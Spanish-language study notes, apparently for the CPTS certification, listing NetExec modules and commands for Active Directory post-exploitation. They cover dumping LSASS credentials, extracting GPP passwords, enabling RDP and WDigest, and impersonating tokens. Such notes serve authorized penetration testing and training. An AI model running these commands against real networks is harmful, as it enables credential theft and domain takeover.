---
tags:
  - windows
  - active-directory
  - netexec
  - modulos
  - enum
  - post-explotacion
---
## Uso

NetExec tiene un sistema de módulos que extiende enormemente su funcionalidad más allá de las operaciones base. Los módulos son scripts especializados que automatizan tareas concretas como buscar credenciales, ejecutar ataques específicos, o recopilar información detallada. Cada protocolo (smb, ldap, winrm, etc.) tiene su propio conjunto de módulos disponibles.

Casos de uso principales:
- Listar módulos disponibles por protocolo
- Ejecutar módulos de enumeración avanzada
- Combinar módulos con opciones para personalizar el comportamiento
- Automatizar tareas repetitivas de post-explotación

---

## Cheat Sheet

```bash
# Listar todos los módulos disponibles para SMB
nxc smb -L

# Listar módulos para LDAP
nxc ldap -L

# Listar módulos para WinRM
nxc winrm -L

# Ver opciones de un módulo específico
nxc smb -M <modulo> --options

# Ejecutar un módulo
nxc smb <IP> -u <user> -p <pass> -M <modulo>

# Ejecutar módulo con opciones
nxc smb <IP> -u <user> -p <pass> -M <modulo> -o OPCION=valor

# Módulos de enumeración más útiles
nxc smb <IP> -u <u> -p <p> -M gpp_password        # GPP passwords
nxc smb <IP> -u <u> -p <p> -M gpp_autologin       # AutoLogon credentials
nxc smb <IP> -u <u> -p <p> -M spider_plus         # Spider shares
nxc smb <IP> -u <u> -p <p> -M enum_av             # Detectar AV/EDR
nxc smb <IP> -u <u> -p <p> -M lsassy              # Dump credenciales con lsassy
nxc smb <IP> -u <u> -p <p> -M nanodump            # Dump LSASS con nanodump
nxc smb <IP> -u <u> -p <p> -M procdump            # Dump LSASS con procdump
nxc smb <IP> -u <u> -p <p> -M rdp                 # Habilitar RDP
nxc smb <IP> -u <u> -p <p> -M wdigest             # Habilitar WDigest
nxc smb <IP> -u <u> -p <p> -M impersonate         # Impersonar token

# Módulos LDAP útiles
nxc ldap <IP> -u <u> -p <p> -M get-desc-users     # Descripciones de usuarios
nxc ldap <IP> -u <u> -p <p> -M ldap-checker       # Verificar firma LDAP
nxc ldap <IP> -u <u> -p <p> -M maq                # Machine Account Quota
nxc ldap <IP> -u <u> -p <p> -M pso                # Password Settings Objects

# Guardar output de módulo
nxc smb <IP> -u <u> -p <p> -M spider_plus 2>&1 | tee output_spider.txt
```

Módulos más usados en CPTS:

| Módulo | Protocolo | Descripción |
|---|---|---|
| `gpp_password` | smb | Busca cpassword en SYSVOL |
| `lsassy` | smb | Dump de credenciales en memoria |
| `spider_plus` | smb | Spider completo de shares |
| `get-desc-users` | ldap | Contraseñas en descripciones de AD |
| `maq` | ldap | Machine Account Quota |
| `enum_av` | smb | Detecta AV instalado |
| `wdigest` | smb | Habilita WDigest en registro |

---

## Troubleshooting

**`Module not found`**
- Verificar nombre exacto del módulo con `nxc smb -L | grep <termino>`
- El nombre distingue mayúsculas/minúsculas en algunos casos

**Módulo ejecuta pero no devuelve output**
- Puede requerir privilegios de administrador local: verificar con `Pwn3d!`
- Algunos módulos solo funcionan en ciertos OS; revisar descripción con `--options`

**Error de dependencias en módulo**
- Algunos módulos (lsassy, procdump) requieren binarios externos en el PATH de Kali
- Instalar: `pip3 install lsassy` o las dependencias que indique el error

**`-o` opciones no reconocidas**
- Ver las opciones exactas con: `nxc smb -M <modulo> --options`
- Las opciones son MAYUSCULAS normalmente: `-o SHARE=C$`

**El módulo `spider_plus` tarda mucho**
- Limitar a un share específico: `-o SHARE=<nombre>`
- Usar `-o DOWNLOAD_FLAG=False` para solo indexar sin descargar
- Filtrar extensiones: `-o EXCLUDE_EXTS=exe,dll`
